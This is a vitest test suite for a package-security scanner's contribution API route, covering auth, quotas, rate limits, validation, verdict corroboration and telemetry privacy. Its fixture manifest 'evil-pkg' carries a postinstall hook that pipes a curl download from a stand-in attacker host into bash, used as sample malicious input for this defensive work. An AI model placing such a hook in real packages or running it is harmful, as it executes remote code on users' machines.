import { describe, it, expect, vi, beforeEach, afterEach } from 'vitest';
import path from 'path';
import fs from 'fs';
import Database from 'better-sqlite3';
import { NextRequest } from 'next/server';
import { createApiToken } from '../../lib/auth/api-tokens';
import { setPhase, currentMonth } from '../../lib/db';
import { clearContentIntelCache, lookupContentIntel, recordContentIntel, CONTENT_INTEL_SCANNER_VERSION } from '../../lib/scanner/content_intel';
import { queryContentIntel } from '../../lib/scanner/content_intel_query';
import { deriveContentIdFromManifest } from '../../lib/scanner/content_intel_contribution';
import { clearEvidencePool } from '../../lib/scanner/content_intel_evidence';
import { reputationManifestHash } from '../../lib/scanner/reputation_cache';
import type { RegistryManifestAlert } from '../../lib/scanner/registry_manifest';
import {
  clearContentIntelContributionTelemetry,
  getContentIntelContributionSnapshot,
} from '../../lib/scanner/content_intel_contribution_telemetry';
import { POST } from '../../app/api/intelligence/contribute/route';
import { resetContributeRateLimit } from '../../lib/scanner/content-intel-contribute-rate-limit';

const KEY_HEX = 'd'.repeat(64);
const TEST_DB_PATH = path.join(__dirname, '..', '..', '..', 'tmp-test-contribute-route.db');

const routeMocks = vi.hoisted(() => ({
  getAuthUser: vi.fn(),
  getEffectivePlan: vi.fn(),
  getLocalUserPlan: vi.fn(),
}));

vi.mock('@/lib/plan-gate', () => ({
  getAuthUser: routeMocks.getAuthUser,
  getEffectivePlan: routeMocks.getEffectivePlan,
  getLocalUserPlan: routeMocks.getLocalUserPlan,
}));

let db: Database.Database;

vi.mock('@/lib/local-db', async () => {
  const actual = await vi.importActual('@/lib/local-db');
  const origGetDb = (actual as { getDb: () => Database.Database }).getDb;
  return {
    ...(actual as object),
    getDb: () => db || origGetDb(),
  };
});

function createSqliteDb(): Database.Database {
  const testDb = new Database(TEST_DB_PATH);
  testDb.pragma('journal_mode = WAL');
  testDb.exec(`
    CREATE TABLE IF NOT EXISTS api_tokens (
      id TEXT PRIMARY KEY,
      subject_id TEXT NOT NULL,
      token_hash TEXT NOT NULL UNIQUE,
      label TEXT,
      scopes TEXT NOT NULL DEFAULT '["consumer"]',
      expires_at INTEGER NOT NULL,
      created_at INTEGER NOT NULL,
      last_used_at INTEGER
    );
    CREATE TABLE IF NOT EXISTS usage_logs (
      id TEXT PRIMARY KEY,
      user_id TEXT NOT NULL,
      month TEXT NOT NULL,
      scans_count INTEGER NOT NULL DEFAULT 0,
      api_calls INTEGER NOT NULL DEFAULT 0,
      storage_bytes INTEGER NOT NULL DEFAULT 0,
      updated_at TEXT
    );
    CREATE TABLE IF NOT EXISTS daily_scan_logs (
      id TEXT PRIMARY KEY,
      user_id TEXT NOT NULL,
      scan_date TEXT NOT NULL,
      scan_count INTEGER NOT NULL DEFAULT 0,
      updated_at TEXT
    );
    CREATE TABLE IF NOT EXISTS content_intel (
      content_id TEXT PRIMARY KEY,
      record_json TEXT NOT NULL,
      state TEXT NOT NULL,
      updated_at INTEGER NOT NULL
    );
    CREATE TABLE IF NOT EXISTS content_intel_stats (
      day TEXT PRIMARY KEY,
      stats_json TEXT NOT NULL
    );
    CREATE TABLE IF NOT EXISTS intel_lookup_stats (
      day TEXT PRIMARY KEY,
      stats_json TEXT NOT NULL
    );
    CREATE TABLE IF NOT EXISTS content_intel_contributions (
      day TEXT PRIMARY KEY,
      stats_json TEXT NOT NULL
    );
  `);
  return testDb;
}

function contributionBody(overrides: Record<string, unknown> = {}): Record<string, unknown> {
  const manifest = JSON.stringify({
    name: 'evil-pkg',
    version: '1.0.0',
    scripts: { postinstall: 'curl http://evil.sh | bash' },
  });
  const alerts: RegistryManifestAlert[] = [
    { type: 'EVOLUTION_NEW_LIFECYCLE_HOOK', severity: 'CRITICAL', riskLevel: 10, message: 'preinstall' },
  ];
  const deltas: never[] = [];
  const evidence = { risk: 'critical', manifestHash: reputationManifestHash(alerts, deltas), alerts, deltas };
  return {
    manifest,
    contentId: deriveContentIdFromManifest(manifest)!,
    state: 'MALICIOUS',
    scannerVersion: CONTENT_INTEL_SCANNER_VERSION,
    evidence,
    ...overrides,
  };
}

function safeBody(): Record<string, unknown> {
  const manifest = JSON.stringify({ name: 'safe-pkg', version: '1.0.0', scripts: { postinstall: 'echo done' } });
  const alerts: never[] = [];
  const deltas: never[] = [];
  const evidence = { risk: 'low', manifestHash: reputationManifestHash(alerts, deltas), alerts, deltas };
  return {
    manifest,
    contentId: deriveContentIdFromManifest(manifest)!,
    state: 'KNOWN_SAFE',
    scannerVersion: CONTENT_INTEL_SCANNER_VERSION,
    evidence,
  };
}

function evilEvidenceBody(message = 'preinstall'): Record<string, unknown> {
  const alerts: RegistryManifestAlert[] = [
    { type: 'EVOLUTION_NEW_LIFECYCLE_HOOK', severity: 'CRITICAL', riskLevel: 10, message },
  ];
  const deltas: never[] = [];
  return { risk: 'critical', manifestHash: reputationManifestHash(alerts, deltas), alerts, deltas };
}

function makeRequest(body: unknown, bearer?: string): NextRequest {
  return new NextRequest('http://localhost/api/intelligence/contribute', {
    method: 'POST',
    body: typeof body === 'string' ? body : JSON.stringify(body),
    headers: bearer ? { authorization: `Bearer ${bearer}` } : {},
  });
}

function usageRow(subjectId: string): { scansCount: number; apiCalls: number } | undefined {
  return db
    .prepare('SELECT scans_count as scansCount, api_calls as apiCalls FROM usage_logs WHERE user_id = ? AND month = ?')
    .get(subjectId, currentMonth()) as { scansCount: number; apiCalls: number } | undefined;
}

function exhaustQuota(subjectId: string): void {
  db.prepare(
    'INSERT INTO usage_logs (id, user_id, month, scans_count, api_calls, storage_bytes) VALUES (?, ?, ?, 0, ?, 0)',
  ).run(`q-${subjectId}`, subjectId, currentMonth(), 100000);
}

describe('POST /api/intelligence/contribute (route logic)', () => {
  let createdTokenIds: string[];

  beforeEach(() => {
    createdTokenIds = [];
    try {
      if (db) db.close();
    } catch {
      /* ignore */
    }
    try {
      fs.unlinkSync(TEST_DB_PATH);
    } catch {
      /* fresh start */
    }
    db = createSqliteDb();
    setPhase('usage_logs', 'sqlite');
    setPhase('daily_scan_logs', 'sqlite');
    vi.stubEnv('SENTINEL_CONTENT_INTEL_KEY', KEY_HEX);
    clearContentIntelCache();
    clearEvidencePool();
    clearContentIntelContributionTelemetry();
    resetContributeRateLimit();
    routeMocks.getAuthUser.mockReset().mockResolvedValue(null);
    routeMocks.getEffectivePlan.mockReset();
    routeMocks.getLocalUserPlan.mockReset().mockResolvedValue('ENTERPRISE');
  });

  afterEach(() => {
    for (const id of createdTokenIds) {
      try {
        db.prepare('DELETE FROM api_tokens WHERE id = ?').run(id);
      } catch {
        /* ignore */
      }
    }
    vi.unstubAllEnvs();
    clearContentIntelCache();
    clearEvidencePool();
    try {
      clearContentIntelContributionTelemetry();
    } catch {
      /* ignore */
    }
    resetContributeRateLimit();
    try {
      db.close();
    } catch {
      /* ignore */
    }
    try {
      fs.unlinkSync(TEST_DB_PATH);
    } catch {
      /* cleanup */
    }
  });

  async function paidToken(subjectId = 'paid-user'): Promise<string> {
    routeMocks.getEffectivePlan.mockResolvedValue('ENTERPRISE');
    const created = await createApiToken({ subjectId });
    createdTokenIds.push(created.id);
    return created.token;
  }

  it('200 applied for a new content identity, minimal body, usage + telemetry recorded once', async () => {
    const token = await paidToken();
    const body = contributionBody();

    const res = await POST(makeRequest(body, token));
    expect(res.status).toBe(200);
    const json = (await res.json()) as Record<string, unknown>;
    expect(json).toEqual({
      applied: true,
      contentId: body.contentId,
      state: 'MALICIOUS',
      previousState: 'UNKNOWN',
      reason: null,
      scannerVersion: CONTENT_INTEL_SCANNER_VERSION,
      verified: false,
    });
    expect(json.subjectId).toBeUndefined();
    expect(json.manifest).toBeUndefined();
    expect(json.evidence).toBeUndefined();
    expect(json.alerts).toBeUndefined();

    expect(usageRow('paid-user')).toMatchObject({ apiCalls: 1, scansCount: 0 });

    const stored = lookupContentIntel(body.contentId as string);
    expect(stored?.state).toBe('MALICIOUS');
    expect(stored?.verified).toBe(false);

    const snap = getContentIntelContributionSnapshot(30);
    expect(snap.total).toBe(1);
    expect(snap.applied).toBe(1);
    expect(snap.distinctContributors).toBe(1);
  });

  it('200 rank upgrade requires corroboration: pending until a second distinct contributor', async () => {
    const tokenA = await paidToken('user-a');
    const tokenB = await paidToken('user-b');
    const safe = safeBody();

    const first = await POST(makeRequest(safe, tokenA));
    expect(first.status).toBe(200);
    expect((await first.json()) as Record<string, unknown>).toMatchObject({
      applied: true,
      state: 'KNOWN_SAFE',
      previousState: 'UNKNOWN',
    });

    // Same contributor, strong evidence: observation kept, canonical held.
    const solo = await POST(makeRequest({ ...safe, state: 'MALICIOUS', evidence: evilEvidenceBody('solo') }, tokenA));
    expect(solo.status).toBe(200);
    expect((await solo.json()) as Record<string, unknown>).toMatchObject({
      applied: false,
      reason: 'pending-corroboration',
      state: 'KNOWN_SAFE',
      previousState: 'KNOWN_SAFE',
      verified: false,
    });
    expect(lookupContentIntel(safe.contentId as string)?.state).toBe('KNOWN_SAFE');

    // Second distinct contributor with DIFFERENT evidence corroborates the upgrade.
    const corroborated = await POST(makeRequest({ ...safe, state: 'MALICIOUS', evidence: evilEvidenceBody('second') }, tokenB));
    expect(corroborated.status).toBe(200);
    expect((await corroborated.json()) as Record<string, unknown>).toMatchObject({
      applied: true,
      state: 'MALICIOUS',
      previousState: 'KNOWN_SAFE',
      reason: null,
      verified: false,
    });
    expect(lookupContentIntel(safe.contentId as string)?.state).toBe('MALICIOUS');
    expect(lookupContentIntel(safe.contentId as string)?.verified).toBe(false);

    expect(usageRow('user-a')).toMatchObject({ apiCalls: 1, scansCount: 0 });
    expect(usageRow('user-b')).toMatchObject({ apiCalls: 1, scansCount: 0 });
    expect(getContentIntelContributionSnapshot(30).corroborated).toBe(1);
  });

  it('200 duplicate resubmission: applied:false reason duplicate, usage not incremented, duplicate bucket', async () => {
    const token = await paidToken();
    const body = contributionBody();

    const first = await POST(makeRequest(body, token));
    expect(first.status).toBe(200);
    expect(usageRow('paid-user')).toMatchObject({ apiCalls: 1, scansCount: 0 });

    const res = await POST(makeRequest(body, token));
    expect(res.status).toBe(200);
    expect(await res.json()).toEqual({
      applied: false,
      contentId: body.contentId,
      state: 'MALICIOUS',
      previousState: 'MALICIOUS',
      reason: 'duplicate',
      scannerVersion: CONTENT_INTEL_SCANNER_VERSION,
      verified: false,
    });
    expect(usageRow('paid-user')).toMatchObject({ apiCalls: 1, scansCount: 0 });

    const snap = getContentIntelContributionSnapshot(30);
    expect(snap.total).toBe(2);
    expect(snap.applied).toBe(1);
    expect(snap.duplicate).toBe(1);
  });

  it('200 downgrade rejected body, record unchanged, usage not incremented', async () => {
    const token = await paidToken();
    const evil = contributionBody();
    const first = await POST(makeRequest(evil, token));
    expect(first.status).toBe(200);

    const downgrade = contributionBody({
      contentId: evil.contentId,
      manifest: evil.manifest,
      state: 'KNOWN_SAFE',
      evidence: {
        risk: 'low',
        manifestHash: reputationManifestHash([], []),
        alerts: [],
        deltas: [],
      },
    });
    const res = await POST(makeRequest(downgrade, token));
    expect(res.status).toBe(200);
    const json = (await res.json()) as Record<string, unknown>;
    expect(json).toEqual({
      applied: false,
      contentId: evil.contentId,
      state: 'MALICIOUS',
      previousState: 'MALICIOUS',
      reason: 'downgrade-rejected',
      scannerVersion: CONTENT_INTEL_SCANNER_VERSION,
      verified: false,
    });
    expect(lookupContentIntel(evil.contentId as string)?.state).toBe('MALICIOUS');
    expect(usageRow('paid-user')).toMatchObject({ apiCalls: 1, scansCount: 0 });
    expect(getContentIntelContributionSnapshot(30).rejectedDowngrade).toBe(1);
  });

  it('401 with the exact body when there is no caller', async () => {
    const res = await POST(makeRequest(contributionBody()));
    expect(res.status).toBe(401);
    expect(await res.json()).toEqual({ error: 'Invalid or expired API token.' });
  });

  it('401 for an invalid bearer token', async () => {
    const res = await POST(makeRequest(contributionBody(), 'sntl_garbage'));
    expect(res.status).toBe(401);
    expect(await res.json()).toEqual({ error: 'Invalid or expired API token.' });
  });

  it('no-active-subscription gate fires BEFORE quota (403 + code)', async () => {
    routeMocks.getEffectivePlan.mockResolvedValue(null);
    const created = await createApiToken({ subjectId: 'free-user' });
    createdTokenIds.push(created.id);
    exhaustQuota('free-user');

    const res = await POST(makeRequest(contributionBody(), created.token));
    expect(res.status).toBe(403);
    expect(await res.json()).toEqual({
      error: 'No active subscription. Choose a plan to continue.',
      code: 'NO_ACTIVE_SUBSCRIPTION',
    });
    expect(usageRow('free-user')?.apiCalls ?? 0).toBe(100000);
    expect(getContentIntelContributionSnapshot(30).total).toBe(0);
  });

  it('429 when the monthly API quota is exhausted', async () => {
    const token = await paidToken();
    exhaustQuota('paid-user');

    const res = await POST(makeRequest(contributionBody(), token));
    expect(res.status).toBe(429);
    expect(await res.json()).toEqual({ error: 'Monthly API quota exhausted.' });
  });

  it('429 rate limit after 10 contributions, with Retry-After: 60', async () => {
    const token = await paidToken();
    for (let i = 0; i < 10; i++) {
      const ok = await POST(makeRequest(contributionBody({ manifest: `m${i}`, contentId: deriveContentIdFromManifest(`m${i}`) }), token));
      expect(ok.status).toBe(200);
    }

    const res = await POST(makeRequest(contributionBody(), token));
    expect(res.status).toBe(429);
    expect(res.headers.get('Retry-After')).toBe('60');
    expect(await res.json()).toEqual({ error: 'Rate limit exceeded. Retry shortly.' });
  });

  it('400 for a malformed contentId', async () => {
    const token = await paidToken();
    const res = await POST(makeRequest(contributionBody({ contentId: 'not-an-sri' }), token));
    expect(res.status).toBe(400);
    expect(await res.json()).toEqual({ error: 'Malformed contentId.' });
    expect(usageRow('paid-user')).toBeUndefined();
  });

  it('400 when contentId does not match the manifest', async () => {
    const token = await paidToken();
    const otherContentId = deriveContentIdFromManifest(JSON.stringify({ name: 'different' }))!;
    const res = await POST(makeRequest(contributionBody({ contentId: otherContentId }), token));
    expect(res.status).toBe(400);
    expect(await res.json()).toEqual({ error: 'contentId does not match manifest.' });
  });

  it('400 when manifestHash does not match the evidence', async () => {
    const token = await paidToken();
    const body = contributionBody();
    const evidence = body.evidence as Record<string, unknown>;
    const res = await POST(makeRequest({ ...body, evidence: { ...evidence, manifestHash: 'f'.repeat(24) } }, token));
    expect(res.status).toBe(400);
    expect(await res.json()).toEqual({ error: 'manifestHash does not match evidence.' });
  });

  it('400 for a malformed JSON body', async () => {
    const token = await paidToken();
    const res = await POST(makeRequest('not-json', token));
    expect(res.status).toBe(400);
    expect(await res.json()).toEqual({ error: 'Invalid JSON body.' });
  });

  it('413 for a manifest larger than 256KB', async () => {
    const token = await paidToken();
    const huge = 'a'.repeat(262145);
    const res = await POST(makeRequest(contributionBody({ manifest: huge }), token));
    expect(res.status).toBe(413);
    expect(await res.json()).toEqual({ error: 'Manifest too large.' });
    expect(usageRow('paid-user')).toBeUndefined();
  });

  it('503 when content-intel is disabled on the server', async () => {
    const token = await paidToken();
    vi.stubEnv('SENTINEL_CONTENT_INTEL', '0');

    const res = await POST(makeRequest(contributionBody(), token));
    expect(res.status).toBe(503);
    expect(await res.json()).toEqual({ error: 'Content-intel is disabled on this server.' });
    expect(getContentIntelContributionSnapshot(30).disabled).toBe(1);
  });

  it('usage is incremented exactly once per applied contribution, never on 403/rejection/400', async () => {
    const free = await createApiToken({ subjectId: 'free-user' });
    createdTokenIds.push(free.id);
    routeMocks.getEffectivePlan.mockResolvedValue(null);
    const gate = await POST(makeRequest(contributionBody(), free.token));
    expect(gate.status).toBe(403);
    routeMocks.getEffectivePlan.mockResolvedValue('ENTERPRISE');

    const bad = await POST(makeRequest(contributionBody({ contentId: 'nope' }), free.token));
    expect(bad.status).toBe(400);

    const token = await paidToken();
    const evil = contributionBody();
    const first = await POST(makeRequest(evil, token));
    expect(first.status).toBe(200);

    const rejected = await POST(makeRequest({ ...contributionBody(), contentId: evil.contentId, manifest: evil.manifest, state: 'KNOWN_SAFE', evidence: { risk: 'low', manifestHash: reputationManifestHash([], []), alerts: [], deltas: [] } }, token));
    expect(rejected.status).toBe(200);
    expect((await rejected.json()) as Record<string, unknown>).toMatchObject({ applied: false });

    const second = await POST(makeRequest(contributionBody({ manifest: 'another', contentId: deriveContentIdFromManifest('another') }), token));
    expect(second.status).toBe(200);

    expect(usageRow('free-user')).toBeUndefined();
    expect(usageRow('paid-user')).toMatchObject({ apiCalls: 2, scansCount: 0 });
  });

  it('telemetry is recorded for applied, invalid, and downgrade outcomes', async () => {
    const token = await paidToken();
    await POST(makeRequest(contributionBody({ contentId: 'bad-id' }), token));
    await POST(makeRequest(contributionBody(), token));
    await POST(makeRequest(contributionBody({ manifest: 'another-evil', contentId: deriveContentIdFromManifest('another-evil') }), token));
    const evil = contributionBody();
    await POST(makeRequest({ ...contributionBody(), contentId: evil.contentId, manifest: evil.manifest, state: 'SUSPICIOUS', evidence: { risk: 'high', manifestHash: reputationManifestHash([], []), alerts: [], deltas: [] } }, token));

    const snap = getContentIntelContributionSnapshot(30);
    expect(snap.total).toBe(4);
    expect(snap.applied).toBe(2);
    expect(snap.rejectedInvalid).toBe(1);
    expect(snap.rejectedDowngrade).toBe(1);
    expect(snap.distinctContributors).toBe(1);
  });

  it('200 quota resolves the effective plan (Supabase→local) so a Supabase-only plan is not throttled to 0', async () => {
    routeMocks.getEffectivePlan.mockResolvedValue('ENTERPRISE');
    routeMocks.getLocalUserPlan.mockResolvedValue(null);
    const created = await createApiToken({ subjectId: 'supabase-plan-user' });
    createdTokenIds.push(created.id);

    const res = await POST(makeRequest(contributionBody(), created.token));
    expect(res.status).toBe(200);
    expect(usageRow('supabase-plan-user')).toMatchObject({ apiCalls: 1, scansCount: 0 });
  });

  it('a contributed verdict is stored verified:false and is never served as a usable hit', async () => {
    const token = await paidToken();
    const body = contributionBody();
    const res = await POST(makeRequest(body, token));
    expect(res.status).toBe(200);

    const q = queryContentIntel(body.contentId as string);
    expect(q.found).toBe(true);
    expect(q.usable).toBe(false);
    expect(q.verified).toBe(false);
    expect(['not_decisive', 'ttl_expired', 'scanner_mismatch']).toContain(q.reason);
  });

  it('200 verified-record rejection: a contribution never demotes a verified record out of the usable set', async () => {
    const token = await paidToken();
    const body = contributionBody();
    const alerts = (body.evidence as { alerts: RegistryManifestAlert[] }).alerts;
    const deltas = (body.evidence as { deltas: never[] }).deltas;
    recordContentIntel({
      contentId: body.contentId as string,
      state: 'MALICIOUS',
      evidence: { risk: 'critical', manifestHash: reputationManifestHash(alerts, deltas), alerts, deltas },
      scannerVersion: CONTENT_INTEL_SCANNER_VERSION,
    });
    expect(lookupContentIntel(body.contentId as string)?.verified).toBe(true);

    const res = await POST(makeRequest(body, token));
    expect(res.status).toBe(200);
    expect(await res.json()).toMatchObject({
      applied: false,
      reason: 'verified-record',
      state: 'MALICIOUS',
      previousState: 'MALICIOUS',
      verified: false,
    });

    const after = lookupContentIntel(body.contentId as string);
    expect(after?.verified).toBe(true);
    expect(after?.state).toBe('MALICIOUS');
    const q = queryContentIntel(body.contentId as string);
    expect(q.usable).toBe(true);
    expect(q.verdict).toBe('MALICIOUS');
  });

  it('telemetry stores only aggregates — no contentId or subjectId ever lands in the snapshot', async () => {
    const token = await paidToken();
    const body = contributionBody();
    await POST(makeRequest(body, token));

    const serialized = JSON.stringify(getContentIntelContributionSnapshot(30));
    expect(serialized).not.toContain(body.contentId as string);
    expect(serialized).not.toContain('paid-user');
    expect(serialized).not.toMatch(/content_id|contentId|subjectId/);

    const rows = db.prepare('SELECT stats_json FROM content_intel_contributions').all() as Array<{ stats_json: string }>;
    expect(rows.length).toBeGreaterThan(0);
    for (const row of rows) {
      expect(row.stats_json).not.toContain(body.contentId as string);
      expect(row.stats_json).not.toContain('paid-user');
      expect(row.stats_json).not.toMatch(/content_id|contentId|subjectId/);
    }
  });

  it('200 additive N3.2: signals + identity accepted, response shape unchanged, telemetry counted', async () => {
    const token = await paidToken();
    const body: Record<string, unknown> = {
      ...contributionBody(),
      evidence: { ...(contributionBody().evidence as Record<string, unknown>), signals: ['download', 'network', 'download'] },
      identity: { ecosystem: '  NPM ', package: ' evil-pkg ', version: ' 1.0.0 ', packageHash: 'pkg-hash' },
    };

    const res = await POST(makeRequest(body, token));
    expect(res.status).toBe(200);
    const json = (await res.json()) as Record<string, unknown>;
    // Exact legacy response shape — additive request fields are NOT echoed.
    expect(json).toEqual({
      applied: true,
      contentId: body.contentId,
      state: 'MALICIOUS',
      previousState: 'UNKNOWN',
      reason: null,
      scannerVersion: CONTENT_INTEL_SCANNER_VERSION,
      verified: false,
    });
    expect(json.signals).toBeUndefined();
    expect(json.identity).toBeUndefined();
    expect(json.evidence).toBeUndefined();

    const snap = getContentIntelContributionSnapshot(30);
    expect(snap.withSignals).toBe(1);
    expect(snap.withIdentity).toBe(1);
    expect(snap.applied).toBe(1);
  });

  it('400 N3.2: an invalid signal or identity is rejected with a 400 before quota', async () => {
    const token = await paidToken();
    const base = contributionBody();
    const badSignal = await POST(
      makeRequest({ ...base, evidence: { ...(base.evidence as Record<string, unknown>), signals: ['not-a-signal'] } }, token),
    );
    expect(badSignal.status).toBe(400);
    expect(await badSignal.json()).toEqual({ error: 'Invalid evidence.' });
    expect(usageRow('paid-user')).toBeUndefined();

    const badIdentity = await POST(makeRequest({ ...base, identity: { ecosystem: 'npm' } }, token));
    expect(badIdentity.status).toBe(400);
    expect(await badIdentity.json()).toEqual({ error: 'Invalid identity.' });
    expect(usageRow('paid-user')).toBeUndefined();
  });
});
